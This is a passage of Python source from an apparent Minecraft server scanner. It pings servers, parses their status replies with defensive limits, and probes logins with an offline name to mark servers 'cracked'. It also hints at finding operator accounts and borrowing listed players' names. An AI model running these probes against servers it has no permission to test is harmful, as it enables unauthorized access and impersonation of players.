    ip = entry.get("ip")
    if not ip:
        return None, "Missing IP"
    try:
        host, port = split_host_port(ip)
    except ValueError as exc:
        return None, str(exc)
    result, message = is_cracked_server(host, port)
    return result, message

def run_cracked_verifier_async(entries, callback, progress_cb=None):
    """
    entries: list of ping_server dicts.
    callback(entry, result, message, already_known) invoked from the worker thread.
    progress_cb(done, total) invoked after each entry is processed.
    """
    def worker():
        total = len(entries)
        completed = 0
        pending = []
        known = stored_cracked_verdicts(
            [entry.get("ip") for entry in entries])
        for entry in entries:
            ip = entry.get("ip")
            if known.get(ip) is True:
                callback(entry, True,
                         "Cracked verdict already stored in servers.db",
                         True)
                completed += 1
                if progress_cb:
                    progress_cb(completed, total)
            else:
                pending.append(entry)
        if not pending:
            return
        with ThreadPoolExecutor(max_workers=CRACKED_VERIFY_WORKERS) as executor:
            future_to_entry = {executor.submit(_probe_cracked_entry, entry): entry for entry in pending}
            for fut in as_completed(future_to_entry):
                entry = future_to_entry[fut]
                try:
                    result, message = fut.result()
                except Exception as exc:
                    result, message = None, str(exc)
                if result is True:
                    record_cracked_server(entry.get("ip"), message)
                else:
                    try:
                        label = "No" if result is False else "Unknown"
                        update_server_cracked(entry.get("ip"), label, message or "")
                    except Exception:
                        pass
                callback(entry, result, message, False)
                completed += 1
                if progress_cb:
                    progress_cb(completed, total)
    if not entries:
        return
    threading.Thread(target=worker, daemon=True).start()

# ==================== PING ====================

def varint_encode(number):
    if (not isinstance(number, int) or number < 0
            or number > MAX_VARINT_VALUE):
        raise ValueError(f"Invalid VarInt value {number!r}")
    out = bytearray()
    while True:
        temp = number & 0b01111111
        number >>= 7
        if number != 0:
            temp |= 0b10000000
        out.append(temp)
        if number == 0:
            break
    return bytes(out)

def write_string(s):
    encoded = s.encode('utf-8')
    return varint_encode(len(encoded)) + encoded

def varint_decode(sock):
    number = 0
    for i in range(5):
        byte = sock.recv(1)
        if not byte:
            raise IOError("Socket closed")
        byte = byte[0] 
        number |= (byte & 0x7F) << (7 * i)
        if not (byte & 0x80):
            break
    return number

def recv_bounded(sock, length, limit, timeout=15.0):
    """Read a server-provided payload with a hard size and time limit."""
    if length < 0 or length > limit:
        raise ValueError(f"Packet too large ({length} bytes; limit {limit})")
    deadline = time.monotonic() + timeout
    data = bytearray()
    while len(data) < length:
        if time.monotonic() > deadline:
            raise TimeoutError(
                f"Timed out reading {length}-byte payload (limit {limit})")
        chunk = sock.recv(min(65536, length - len(data)))
        if not chunk:
            raise IOError("Socket closed")
        data.extend(chunk)
    return bytes(data)


def _varint_from_buffer(buf, pos):
    """(value, next_pos), or (None, pos) when the buffer is too short."""
    value = 0
    shift = 0
    while True:
        if pos >= len(buf):
            return None, pos
        byte = buf[pos]
        pos += 1
        value |= (byte & 0x7F) << shift
        if not (byte & 0x80):
            return value, pos
        shift += 7
        if shift > 35:
            raise ValueError("Varint too big")


def recv_status_json(sock, limit=MAX_STATUS_RESPONSE_BYTES):
    """Read a status-response JSON body with as few recv() calls as possible.

    The common case is one packet: a length varint, packet id varint, JSON
    length varint, then the JSON.  A single buffered read usually contains
    all of it, avoiding four separate tiny recv() calls per server.
    """
    buf = bytearray()
    while True:
        chunk = sock.recv(8192)
        if not chunk:
            raise IOError("Socket closed")
        buf.extend(chunk)
        packet_length, pos = _varint_from_buffer(buf, 0)
        if packet_length is None:
            continue
        packet_id, pos2 = _varint_from_buffer(buf, pos)
        if packet_id is None:
            continue
        json_length, pos3 = _varint_from_buffer(buf, pos2)
        if json_length is None:
            continue
        if packet_length < 0 or packet_length > limit + 10:
            raise ValueError(f"Packet too large ({packet_length} bytes; limit {limit})")
        if json_length < 0 or json_length > limit:
            raise ValueError(f"Packet too large ({json_length} bytes; limit {limit})")
        end = pos3 + json_length
        if len(buf) >= end:
            return bytes(buf[pos3:end])
        # Large status payload (often a favicon): read only the remainder.
        buf.extend(recv_bounded(sock, end - len(buf), limit))
        return bytes(buf[pos3:end])


def _text_component_plain(value, limit=MAX_MOTD_CHARS):
    """Flatten a chat component to at most ``limit`` visible characters.

    Unlike minecraft_text_component_to_plain(), this does not insert spaces:
    MOTDs concatenate sibling components, so adding separators would change
    the text the server actually displays.

    Boundaries are enforced while walking the tree.  A hostile status reply
    can contain a deeply nested or very wide component, and building the
    complete string before truncating it would waste memory/CPU.  Depth and
    node caps also prevent recursion errors on adversarial payloads.
    """
    parts = []
    remaining = max(0, int(limit))
    nodes = 0

    def add(piece):
        nonlocal remaining
        if not piece or remaining <= 0:
            return
        try:
            piece = str(piece)[:remaining]
        except Exception:
            return
        parts.append(piece)
        remaining -= len(piece)

    def walk(node, depth):
        nonlocal nodes
        if remaining <= 0 or depth > MAX_COMPONENT_DEPTH:
            return
        nodes += 1
        if nodes > MAX_COMPONENT_NODES:
            return
        if node is None:
            return
        if isinstance(node, str):
            stripped = node.strip()
            if stripped.startswith("{") or stripped.startswith("["):
                try:
                    decoded = json.loads(stripped)
                except Exception:
                    add(node)
                    return
                if isinstance(decoded, (dict, list)):
                    walk(decoded, depth + 1)
                    return
            add(node)
            return
        if isinstance(node, list):
            for item in node:
                walk(item, depth + 1)
                if remaining <= 0 or nodes > MAX_COMPONENT_NODES:
                    break
            return
        if isinstance(node, dict):
            if "text" in node:
                walk(node.get("text"), depth + 1)
            translate = node.get("translate")
            if translate:
                if isinstance(translate, str):
                    translated = MC_TRANSLATE_MESSAGES.get(translate)
                    if translated is None:
                        fallback = node.get("fallback")
                        translated = (fallback if isinstance(fallback, str)
                                      and fallback else translate)
                    add(translated)
                else:
                    walk(translate, depth + 1)
            for key in ("with", "extra"):
                children = node.get(key)
                if not children:
                    continue
                if not isinstance(children, list):
                    children = [children]
                for item in children:
                    walk(item, depth + 1)
                    if remaining <= 0 or nodes > MAX_COMPONENT_NODES:
                        return
            return
        add(node)

    walk(value, 0)
    return "".join(parts)


def parse_description(desc):
    return sanitize_motd(_text_component_plain(desc, MAX_MOTD_CHARS))

def ping_server(entry, proxy=None, persist=True, timeout=None):
    if _SHUTDOWN.is_set():
        return None
    timeout = STATUS_TIMEOUT if timeout is None else max(0.2, float(timeout))
    try:
        host, port = split_host_port(entry)
        with open_connection(host, port, proxy=proxy,
                             timeout=timeout) as sock:
            sock.settimeout(timeout)

            handshake = (
                varint_encode(0x00) +
                varint_encode(PROTOCOL_VERSION) +
                write_string(host) +
                struct.pack('>H', port) +
                varint_encode(1)
            )
            sock.sendall(varint_encode(len(handshake)) + handshake +
                         varint_encode(1) + b'\x00')

            data = recv_status_json(sock).decode('utf-8')
            response = json.loads(data)
            if not isinstance(response, dict):
                return None

            motd = parse_description(response.get('description', ''))[:MAX_MOTD_CHARS]
            players_obj = response.get('players') or {}
            if not isinstance(players_obj, dict):
                players_obj = {}
            try:
                players = max(0, min(int(players_obj.get('online', 0) or 0),
                                     MAX_COUNTED_PLAYERS))
            except Exception:
                players = 0
            try:
                max_players = max(0, min(int(players_obj.get('max', 0) or 0),
                                         MAX_COUNTED_PLAYERS))
            except Exception:
                max_players = 0
            # sample is a list of dicts like {"id": "uuid", "name": "playername"}
            sample = players_obj.get('sample') or []
            if not isinstance(sample, list):
                sample = []

            # Normalize sample to list of tuples (id, name)
            players_sample = []
            for p in sample:
                if len(players_sample) >= MAX_SAMPLE_NAMES:
                    break
                if not isinstance(p, dict):
                    continue
                pid = str(p.get('id') or "")[:64]
                pname = _clean_player_name(p.get('name'))
                if pname:
                    players_sample.append((pid, pname))

            # A status sample cannot prove offline mode.  Online-mode
            # servers behind proxies and hybrid-auth servers routinely list
            # offline UUIDs in players.sample, and proxy backends answer a
            # login probe with Login Success while still being part of an
            # online-mode network.  Only the explicit cracked checker /
            # whitelist probe writes a cracked verdict.
            cracked = None

            version_obj = response.get('version') or {}
            if not isinstance(version_obj, dict):
                version_obj = {}
            version = sanitize_motd(version_obj.get('name', 'N/A'))[:MAX_VERSION_CHARS] or "N/A"
            if db_format.is_placeholder_server(motd, version, max_players):
                return None

            result = {
                'ip': f"{host}:{port}",
                'players': players,
                'max_players': max_players,
                'motd': motd,
                'version': version,
                'protocol': sanitize_protocol(
                    version_obj.get('protocol', PROTOCOL_VERSION),
                    PROTOCOL_VERSION),
                'players_sample': players_sample,
                'cracked': cracked
            }
            _remember_protocol(result['ip'], result['protocol'])
            if persist:
                try:
                    record_server_result(result, source="scan")
                except Exception:
                    pass
            return result
    except:
        return None

def format_player_list(sample):
    """
    Returns a comma-separated string of player names from the sample, or "-" if none.
    """
    names = []
    for item in sample or []:
        name = None
        if isinstance(item, (list, tuple)) and len(item) >= 2:
            name = item[1]
        elif isinstance(item, dict):
            name = item.get("name")
        cleaned = display_text(_clean_player_name(name), PLAYER_NAME_MAX_LEN)
        if cleaned:
            names.append(cleaned)
        if len(names) >= MAX_SAMPLE_NAMES:
            break
    return ", ".join(names) if names else "-"


# ==================== CRACKED SERVER CHECKER ====================

PACKET_LENGTH_LIMIT_LOGIN = 100000
DECOMPRESSED_LIMIT_LOGIN = 2 * 1024 * 1024
LOGIN_PACKET_BUDGET = 64
LOGIN_PROBE_DEADLINE = 8.0
WHITELIST_PROBE_DEADLINE = 20.0
DEFAULT_STATUS_PROTOCOL = 773
OP_FINDER_PACKET_LIMIT = 2 * 1024 * 1024
OP_FINDER_DECOMPRESSED_LIMIT = 4 * 1024 * 1024
OP_FINDER_PROBE_DEADLINE = 12.0
OP_FINDER_PLAY_GRACE = 1.5
OP_FINDER_CONNECT_TIMEOUT = 6.0
OP_FINDER_SECOND_JOIN_DELAY = 0.5
OP_FINDER_SETTLE_DELAY = 0.3
OP_FINDER_THROTTLE_DELAYS = (5.0, 15.0)
OP_FINDER_MAX_PARALLEL = 64
OP_FINDER_AUTH_GRACE = 2.5
USERNAME_PATTERN = re.compile(r"^[A-Za-z0-9_]{1,16}$")
# Fixed login name for offline (no-account) probes: a real-looking username
# so servers don't reject odd characters, and random names stay out of their
# console. It is still redacted to "[name]" in our own logs/DB.
OFFLINE_PROBE_NAME = "karkat"

def recv_varint(sock):
    value = 0
    shift = 0
    while True:
        raw = sock.recv(1)
        if not raw:
            raise ConnectionError("Socket closed while reading varint")
        byte = raw[0]
        value |= (byte & 0x7F) << shift
        if not (byte & 0x80):
            return value
        shift += 7
        if shift > 35:
            raise ValueError("Varint too big")

def recv_exact(sock, length, limit=PACKET_LENGTH_LIMIT_LOGIN):
    if length < 0 or length > limit:
        raise ValueError(f"Refusing to read {length} bytes (limit {limit})")
    data = b""
    while len(data) < length:
        chunk = sock.recv(length - len(data))
        if not chunk:
            raise ConnectionError("Socket closed while reading data")
        data += chunk
    return data

def recv_mc_string(sock, limit=PACKET_LENGTH_LIMIT_LOGIN):
    length = recv_varint(sock)
    if length < 0 or length > limit:
        raise ValueError(f"String too long ({length} bytes; limit {limit})")
    raw = recv_exact(sock, length)
    return raw.decode("utf-8", errors="ignore")

def read_varint_from_bytes(buf, pos):
    value = 0
    shift = 0
    while True:
        if pos >= len(buf):
            raise ValueError("Buffer ended while reading varint")
        byte = buf[pos]
        pos += 1
        value |= (byte & 0x7F) << shift
        if not (byte & 0x80):
            break
        shift += 7
        if shift > 35:
            raise ValueError("Varint too big in buffer")
    return value, pos

def read_mc_string_from_bytes(buf, pos):
    length, pos = read_varint_from_bytes(buf, pos)
    end = pos + length
    if end > len(buf):
        raise ValueError("String length outside buffer")
    raw = buf[pos:end]
    pos = end
    return raw.decode("utf-8", errors="ignore"), pos

class EncryptedSocket:
    def __init__(self, sock, shared_secret):
        self.sock = sock
        self.encryptor, self.decryptor = _make_cfb8_pair(
            shared_secret, shared_secret)

    def recv(self, length):
        data = self.sock.recv(length)
        return self.decryptor.update(data) if data else data

    def sendall(self, data):
        self.sock.sendall(self.encryptor.update(data))

    def close(self):
        self.sock.close()

def send_mc_packet(sock, body):
    sock.sendall(varint_encode(len(body)) + body)

def bounded_decompress(data, declared_len, limit=DECOMPRESSED_LIMIT_LOGIN):
    """Decompress one zlib login packet without allowing a zip bomb.

    The compressed payload is already capped by PACKET_LENGTH_LIMIT_LOGIN,
    but that does not cap how much it expands to. The declared length is
    checked first, and zlib itself is only allowed to produce limit+1 bytes.
    """
    if declared_len < 0 or declared_len > limit:
        raise ValueError(
            f"Decompressed packet too large ({declared_len} bytes; limit {limit})")
    decompressor = zlib.decompressobj()
    out = decompressor.decompress(data, limit + 1)
    if len(out) > limit or decompressor.unconsumed_tail:
        raise ValueError(f"Decompressed packet exceeds limit {limit}")
    if not decompressor.eof:
        raise ValueError("Compressed packet is truncated")
    if len(out) != declared_len:
        raise ValueError(
            f"Decompressed length {len(out)} != declared {declared_len}")
    return out

def unpack_login_packet(packet_data, compression_threshold):
    if compression_threshold >= 0:
        data_len, pos = read_varint_from_bytes(packet_data, 0)
        if data_len == 0:
            return packet_data[pos:]
        return bounded_decompress(packet_data[pos:], data_len)
    return packet_data

def offline_uuid_nodash(name):
    """Java's OfflinePlayer UUID (no dashes), cached per player name."""
    name = str(name or "")
    try:
        return _OFFLINE_UUID_CACHE[name]
    except KeyError:
        pass
    h = hashlib.md5()
    h.update(b"OfflinePlayer:")
    h.update(name.encode("utf-8"))
    data = bytearray(h.digest())
    data[6] = (data[6] & 0x0F) | 0x30
    data[8] = (data[8] & 0x3F) | 0x80
    result = bytes(data).hex()
    with _OFFLINE_UUID_CACHE_LOCK:
        if len(_OFFLINE_UUID_CACHE) >= MAX_OFFLINE_UUID_CACHE:
            _OFFLINE_UUID_CACHE.clear()
        _OFFLINE_UUID_CACHE[name] = result
    return result

# --- Modloader (Forge / NeoForge) detection ---------------------------------
# NeoForge/Forge servers advertise themselves in the status ping
# ("modinfo"/"forgeData"/"isModded" keys, or "neoforge"/"forge" in the
# version string) and later via login plugin channels ("neoforge:", "forge:",
# "fml:"). We surface a warning so modded hits are not mistaken for vanilla.

def detect_modloader_from_status(data, version_hint=""):
    """Return (loader, detail) e.g. ("NeoForge", "...") or (None, "")."""
    try:
        blob = json.dumps(data or {}).lower()
    except Exception:
        blob = ""
    version_name = ""
    try:
        version_name = str(((data or {}).get("version") or {}).get("name") or "")
    except Exception:
        version_name = ""
    if not version_name and version_hint:
        version_name = str(version_hint or "")
    low_version = (version_name or "").lower()

    has_neoforge_marker = (
        "neoforge" in blob or "neoforge" in low_version
    )
    if has_neoforge_marker:
        detail = version_name or "status lists NeoForge markers"
        return "NeoForge", detail

    modinfo = (data or {}).get("modinfo") if isinstance(data, dict) else None
    forge_data = (data or {}).get("forgeData") if isinstance(data, dict) else None
    is_modded = (data or {}).get("isModded") if isinstance(data, dict) else None
    if isinstance(modinfo, dict):
        mod_type = str(modinfo.get("type") or "")
        mods = modinfo.get("modList") or modinfo.get("mods") or []
        try:
            n = len(mods)
        except Exception:
            n = 0
        return "Forge", f"{mod_type or 'modinfo'} ({n} mods) {version_name}".strip()
    if forge_data is not None:
        return "Forge", f"forgeData present {version_name}".strip()
    if is_modded is True:
        return "Modded", f"isModded {version_name}".strip()

    for marker, loader in (
        ("forge", "Forge"),
        ("fml", "Forge"),
        ("fabric", "Fabric"),
        ("quilt", "Quilt"),
        ("paper", "Paper"),
        ("spigot", "Spigot"),
        ("bungeecord", "BungeeCord"),
        ("velocity", "Velocity"),
    ):
        if marker in low_version or (blob and f'"{marker}"' in blob):
            return loader, version_name or f"status mentions {marker}"
    if version_hint and "neoforge" in str(version_hint).lower():
        return "NeoForge", str(version_hint)
    return None, ""


def detect_modloader_from_channel(channel):
    low = (channel or "").lower()
    if "neoforge" in low:
        return "NeoForge", channel
    if "forge" in low or low.startswith("fml:") or low == "fml":
        return "Forge", channel
    return None, ""


def mod_warning_text(loader, detail=""):
    detail = display_text(detail or "")
    base = f"{loader} modded server"
    if detail and detail.lower() != loader.lower():
        short = detail if len(detail) <= 80 else detail[:77] + "..."
        return f"WARNING: {base} ({short}) - client mods required"
    return f"WARNING: {base} - client mods required"


def append_mod_warning(message, mod_warning):
    if not mod_warning:
        return message or ""
    if mod_warning.lower() in (message or "").lower():
        return message or ""
    return f"{message} [{mod_warning}]" if message else f"[{mod_warning}]"


def get_server_status_full(host, port=25565, proxy=None):
    """Status ping returning (protocol, sample_names, sample_hint, status_data).

    status_data is the raw status JSON dict (or {} on failure). This never
    touches Mojang auth; it is safe for cracked servers.
    """
    sock = None
    try:
        sock = open_connection(host, port, proxy=proxy, timeout=4)
        handshake = (
            varint_encode(0) +
            varint_encode(DEFAULT_STATUS_PROTOCOL) +
            write_string(host) +
            struct.pack(">H", port) +
            varint_encode(1)
        )
        sock.sendall(varint_encode(len(handshake)) + handshake +
                     varint_encode(1) + b"\x00")

        status_json = recv_status_json(sock).decode("utf-8", errors="ignore")
        data = json.loads(status_json)
        if not isinstance(data, dict):
            data = {}

        version_obj = data.get("version") or {}
        if not isinstance(version_obj, dict):
            version_obj = {}
        proto = sanitize_protocol(
            version_obj.get("protocol", DEFAULT_STATUS_PROTOCOL),
            DEFAULT_STATUS_PROTOCOL)

        sample_names = []
        sample_hint = None
        players = data.get("players") or {}
        if not isinstance(players, dict):
            players = {}
        samples = players.get("sample") or []
        if not isinstance(samples, list):
            samples = []
        sample_count = 0
        offline_matches = 0
        for player in samples:
            if len(sample_names) >= MAX_SAMPLE_NAMES:
                break
            if not isinstance(player, dict):
                continue
            name = _clean_player_name(player.get("name"))
            pid = str(player.get("id") or "")[:64]
            if not name or not pid:
                continue
            sample_count += 1
            sample_names.append(name)
            offline_id = offline_uuid_nodash(name)
            reported = pid.replace("-", "").lower()
            if offline_id == reported:
                offline_matches += 1

        if sample_count:
            # Only an all-offline sample is a meaningful offline-mode hint.
            sample_hint = offline_matches == sample_count
        else:
            sample_hint = None

        return proto, sample_names, sample_hint, data
    except Exception:
        return DEFAULT_STATUS_PROTOCOL, [], None, {}
    finally:
        if sock:
            try:
                sock.close()
            except Exception:
                pass


def get_server_status_info(host, port=25565, proxy=None):
    proto, sample_names, sample_hint, _data = get_server_status_full(host, port, proxy=proxy)
    return proto, sample_names, sample_hint

def get_server_protocol(host, port=25565):
    proto, _, _ = get_server_status_info(host, port)
    return proto

def build_login_start(username, protocol):
    body = varint_encode(0)
    body += write_string(username)
    if protocol >= 759:
        uid = uuid.uuid4()
        body += uid.int.to_bytes(16, "big")
    return body

def pick_username(sample_names):
    valid = [name for name in sample_names if USERNAME_PATTERN.match(name)]
    if valid:
        return random.choice(valid)
    return "Notch"

def login_probe(host, port=25565, protocol=None, username=OFFLINE_PROBE_NAME):
    """Minimal mode probe: handshake + Login Start, then first server packet.

    With a known protocol this avoids the status ping entirely.  The first
    Encryption Request proves online mode; Login Success without encryption
    proves offline/cracked.  A kick before encryption is inconclusive.
    Cracked probes always use the offline name ``karkat``; no Mojang auth is
    involved regardless of stored accounts.
    """
    sample_names = []
    sample_offline_hint = None
    if protocol is None:
        protocol, sample_names, sample_offline_hint = get_server_status_info(host, port)
    protocol = sanitize_protocol(protocol, DEFAULT_STATUS_PROTOCOL)
    if not username:
        username = OFFLINE_PROBE_NAME
    sock = None
    saw_encryption_request = False
    compression_threshold = -1

    try:
        sock = socket.create_connection((host, port), timeout=6)
        sock.settimeout(2.0)

        handshake = (
            varint_encode(0) +
            varint_encode(protocol) +
            write_string(host) +
            struct.pack(">H", port) +
            varint_encode(2)
        )
        sock.sendall(varint_encode(len(handshake)) + handshake)
        login_start = build_login_start(username, protocol)
        sock.sendall(varint_encode(len(login_start)) + login_start)

        deadline = time.monotonic() + LOGIN_PROBE_DEADLINE
        packets = 0
        while True:
            packets += 1
            if packets > LOGIN_PACKET_BUDGET:
                raise ValueError(
                    f"Login packet budget exceeded ({LOGIN_PACKET_BUDGET} packets)")
            if time.monotonic() > deadline:
                raise ValueError(
                    f"Login probe timed out after {LOGIN_PROBE_DEADLINE:g}s")
            packet_length = recv_varint(sock)
            if packet_length > PACKET_LENGTH_LIMIT_LOGIN:
                raise ValueError("Packet too large")
            packet_data = recv_exact(sock, packet_length)

            if compression_threshold >= 0:
                data_len, pos = read_varint_from_bytes(packet_data, 0)
                if data_len == 0:
                    buf = packet_data[pos:]
                else:
                    buf = bounded_decompress(packet_data[pos:], data_len)
            else:
                buf = packet_data
                pos = 0

            packet_id, pos = read_varint_from_bytes(buf, 0)

            if packet_id == 0x03:
                threshold, _ = read_varint_from_bytes(buf, pos)
                compression_threshold = threshold
                continue

            if packet_id == 0x01:  # Encryption Request
                saw_encryption_request = True
                # Encryption Request is definitive: the server requires
                # Mojang auth.  Ignore players.sample here; online-mode
                # proxies can still expose offline UUIDs in that list.
                return False, "ONLINE-MODE (Mojang auth required)"

            if packet_id == 0x02:  # Login Success
                msg = f"CRACKED (offline-mode) - login success as {username}"
                if sample_offline_hint is True:
                    msg += " [players.sample also indicates offline-mode]"
                elif sample_offline_hint is False:
                    msg += " [players.sample looks online-mode]"
                return True, msg

            if packet_id == 0x04:  # Login Plugin Request
                if not saw_encryption_request:
                    # A proxy/modded server can send a plugin request before
                    # auth; this does not prove offline mode.
                    return None, "UNKNOWN MODE (login plugin before auth)"
                return False, "ONLINE-MODE + login plugin (secure/proxied)"

            if packet_id == 0x00:  # Disconnect
                reason, _ = read_mc_string_from_bytes(buf, pos)
                reason = sanitize_motd(reason)[:500]
                low = (reason or "").lower()
                clean = low
                if "outdated client" in low or "outdated server" in low:
                    return None, "VERSION MISMATCH (outdated client or server)"
                if "rate" in low and "limit" in low:
                    return None, "RATE-LIMITED, slow down probes"

                shown = display_text(reason, 200)
                if saw_encryption_request:
                    # Auth was already demanded; a later whitelist/plugin
                    # kick does not make the server offline-mode.
                    return False, f"ONLINE-MODE (disconnect: {shown})"
                if "whitelist" in clean or "white list" in clean:
                    # Whitelist checks can run before encryption even on an
                    # online-mode server/proxy.  This is not proof of mode.
                    return None, f"UNKNOWN MODE (whitelist message: {display_text(reason, 500)})"
                if ("throttl" in low or "too fast" in low
                        or "try again" in low):
                    return None, f"THROTTLED, retry later: {shown}"
                return None, f"UNKNOWN MODE (disconnect: {shown})"

            # Unknown login packets are ignored.

    except socket.timeout:
        # A sample-UUID hint is not enough on its own.  Reporting Unknown
        # leaves the existing DB verdict untouched instead of turning a
        # timeout into a false cracked result.
        return None, "Timed out waiting for login response"
    except Exception as exc:
        return None, f"Error: {str(exc)[:80]}"
    finally:
        if sock:
            try:
                sock.close()
            except Exception:
                pass

def is_cracked_server(host, port=25565):
    """
    Returns (result, message) where result is True/False/None (cracked/online/unknown).
    Uses the offline name karkat; no account or Mojang auth is needed.
    """
    return login_probe(host, port, username=OFFLINE_PROBE_NAME)

def query_unknown_cracked(limit=None, randomize=False):
    """Online servers whose cracked state is still unknown."""
    _ensure_server_db()
    import sqlite3
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            con.row_factory = sqlite3.Row
            order = "RANDOM()" if randomize else "last_seen DESC"
            sql = ("SELECT ip_port, protocol FROM servers"
                   " WHERE cracked IS NULL AND online != 0"
                   f" ORDER BY {order}")
            if limit:
                sql += " LIMIT ?"
                cur = con.execute(sql, (max(1, int(limit)),))
            else:
                cur = con.execute(sql)
            return [dict(row) for row in cur.fetchall()]
        finally:
            con.close()


def query_unknown_whitelist(limit=1, after_rowid=0):
    """Online servers with no whitelist verdict, in stable rowid order.

    Only rows that have never received a whitelist label are selected; an
    existing ``Unknown``/``Whitelisted``/... value counts as stored info.
    ``after_rowid`` lets a long-running caller resume where it left off
    instead of rescanning the front of the table on every probe.
    """
    _ensure_server_db()
    import sqlite3
    try:
        limit = max(1, int(limit or 1))
    except Exception:
        limit = 1
    try:
        after_rowid = max(0, int(after_rowid or 0))
    except Exception:
        after_rowid = 0
    with _SERVER_DB_LOCK:
        con = _server_db_connect()
        try:
            con.row_factory = sqlite3.Row
            sql = ("SELECT rowid AS rowid, ip_port, version, protocol"
                   " FROM server_state"
                   " WHERE online != 0"
                   " AND (whitelist IS NULL OR TRIM(whitelist) = '')"
                   " AND rowid > ?"
                   " ORDER BY rowid LIMIT ?")
            return [dict(row) for row in con.execute(
                sql, (after_rowid, limit)).fetchall()]
        finally:
            con.close()


def recheck_cracked_ips(entries, progress_cb=None, stop_event=None,
                        workers=None):
    """Probe entries with the minimal login handshake and persist verdicts.

    ``entries`` may be ip:port strings or dicts with ``ip_port``/``protocol``.
    Returns a list of ``(ip_port, result, message)``; result is True for
    cracked, False for online-mode, and None when the probe was inconclusive.
    """
    parsed = []
    seen = set()
    for item in entries or []:
        if isinstance(item, dict):
            ip = strict_ip_port(item.get("ip_port"))
            protocol = sanitize_protocol(item.get("protocol"))
        else:
            ip = strict_ip_port(item)
            protocol = _stored_protocol(ip) if ip else None
        if not ip or ip in seen:
            continue
        seen.add(ip)
        parsed.append((ip, protocol))
    if not parsed:
        return []
    known = stored_cracked_verdicts([ip for ip, _protocol in parsed])
    try:
        workers = int(workers or CRACKED_VERIFY_WORKERS)
    except Exception:
        workers = CRACKED_VERIFY_WORKERS
    workers = max(1, min(workers, len(parsed)))
    results = []

    def probe(item):
        ip, protocol = item
        try:
            host, port = split_host_port(ip)
            result, message = login_probe(host, port, protocol=protocol,
                                          username=OFFLINE_PROBE_NAME)
            return ip, result, message
        except Exception as exc:
            return ip, None, str(exc)[:200]

    with ThreadPoolExecutor(max_workers=workers) as executor:
        futures = []
        for item in parsed:
            if stop_event is not None and stop_event.is_set():
                break
            futures.append(executor.submit(probe, item))
        for done, future in enumerate(as_completed(futures), 1):
            ip, result, message = future.result()
            try:
                if result is True:
                    # Definitive offline-mode login. Refresh the DB verdict;
                    # only add a log line when this server was not already
                    # recorded as cracked in servers.db.
                    if known.get(ip) is True:
                        update_server_cracked(ip, "Yes", message or "")
                    else:
                        record_cracked_server(
                            ip, message or "CRACKED (login success)")
                elif result is False:
                    update_server_cracked(ip, "No", message or "")
            except Exception:
                pass
            results.append((ip, result, message))
            if progress_cb:
                try:
                    progress_cb(done, len(futures), ip, result, message)
                except Exception:
                    pass
    return results


def build_authenticated_login_start(account, protocol):
    body = varint_encode(0)
    body += write_string(account.get("name", "Player")[:16])
    if protocol >= 759:
        try:
            profile_uuid = uuid.UUID(hex=account.get("uuid", ""))
        except Exception:
            profile_uuid = uuid.uuid4()
        body += profile_uuid.int.to_bytes(16, "big")
    return body

def parse_disconnect_reason(buf, pos):
    try:
        reason, _ = read_mc_string_from_bytes(buf, pos)
        return minecraft_text_component_to_plain(reason)[:500]
    except Exception:
        return ""

_NBT_MAX_DEPTH = 32
_NBT_MAX_NODES = 4096


def _nbt_read_string(buf, pos):
    if pos + 2 > len(buf):
        raise ValueError("NBT string length missing")
    length = struct.unpack_from(">H", buf, pos)[0]
    pos += 2
    if pos + length > len(buf):
        raise ValueError("NBT string outside buffer")
    return buf[pos:pos + length].decode("utf-8", errors="replace"), pos + length


def _nbt_read_payload(buf, pos, tag, depth, state):
    if depth > _NBT_MAX_DEPTH:
        raise ValueError("NBT nesting too deep")
    state[0] += 1
    if state[0] > _NBT_MAX_NODES:
        raise ValueError("NBT node limit exceeded")
    if tag == 1:
        if pos + 1 > len(buf): raise ValueError("NBT short read")
        return struct.unpack_from(">b", buf, pos)[0], pos + 1
    if tag == 2:
        if pos + 2 > len(buf): raise ValueError("NBT short read")
        return struct.unpack_from(">h", buf, pos)[0], pos + 2
    if tag == 3:
        if pos + 4 > len(buf): raise ValueError("NBT short read")
        return struct.unpack_from(">i", buf, pos)[0], pos + 4
    if tag == 4:
        if pos + 8 > len(buf): raise ValueError("NBT short read")
        return struct.unpack_from(">q", buf, pos)[0], pos + 8
    if tag == 5:
        if pos + 4 > len(buf): raise ValueError("NBT short read")
        return struct.unpack_from(">f", buf, pos)[0], pos + 4
    if tag == 6:
        if pos + 8 > len(buf): raise ValueError("NBT short read")
        return struct.unpack_from(">d", buf, pos)[0], pos + 8
    if tag == 7:
        if pos + 4 > len(buf): raise ValueError("NBT short read")
        length = struct.unpack_from(">i", buf, pos)[0]
        if length < 0 or pos + 4 + length > len(buf):
            raise ValueError("NBT byte array outside buffer")
        return b"", pos + 4 + length
    if tag == 8:
        return _nbt_read_string(buf, pos)
    if tag == 9:
        if pos + 5 > len(buf): raise ValueError("NBT short read")
        elem_tag = buf[pos]
        length = struct.unpack_from(">i", buf, pos + 1)[0]
        pos += 5
        if length < 0 or length > _NBT_MAX_NODES:
            raise ValueError("NBT list too large")
        out = []
        for _ in range(length):
            value, pos = _nbt_read_payload(
                buf, pos, elem_tag, depth + 1, state)
            out.append(value)
        return out, pos
    if tag == 10:
        out = {}
        while True:
            if pos >= len(buf): raise ValueError("NBT compound truncated")
            child_tag = buf[pos]
            pos += 1
            if child_tag == 0:
                return out, pos
            name, pos = _nbt_read_string(buf, pos)
            value, pos = _nbt_read_payload(
                buf, pos, child_tag, depth + 1, state)
            out[name] = value
    if tag == 11:
        if pos + 4 > len(buf): raise ValueError("NBT short read")
        length = struct.unpack_from(">i", buf, pos)[0]
        if length < 0 or pos + 4 + 4 * length > len(buf):
            raise ValueError("NBT int array outside buffer")
        return [], pos + 4 + 4 * length
    if tag == 12:
        if pos + 4 > len(buf): raise ValueError("NBT short read")
        length = struct.unpack_from(">i", buf, pos)[0]
        if length < 0 or pos + 4 + 8 * length > len(buf):
            raise ValueError("NBT long array outside buffer")
        return [], pos + 4 + 8 * length
    raise ValueError(f"Unknown NBT tag {tag}")


def parse_network_component_reason(buf, pos):
    """Decode the binary NBT chat component used by config/play disconnects."""
    try:
        if pos >= len(buf):
            return ""
        tag = buf[pos]
        node, _ = _nbt_read_payload(buf, pos + 1, tag, 0, [0])
        return sanitize_motd(_text_component_plain(node, 500))[:500]
    except Exception:
        # Some modded proxies still send a JSON string; keep that fallback.
        try:
            reason, _ = read_mc_string_from_bytes(buf, pos)
            return minecraft_text_component_to_plain(reason)[:500]
        except Exception:
            return ""

def read_login_plugin_channel(buf, pos):
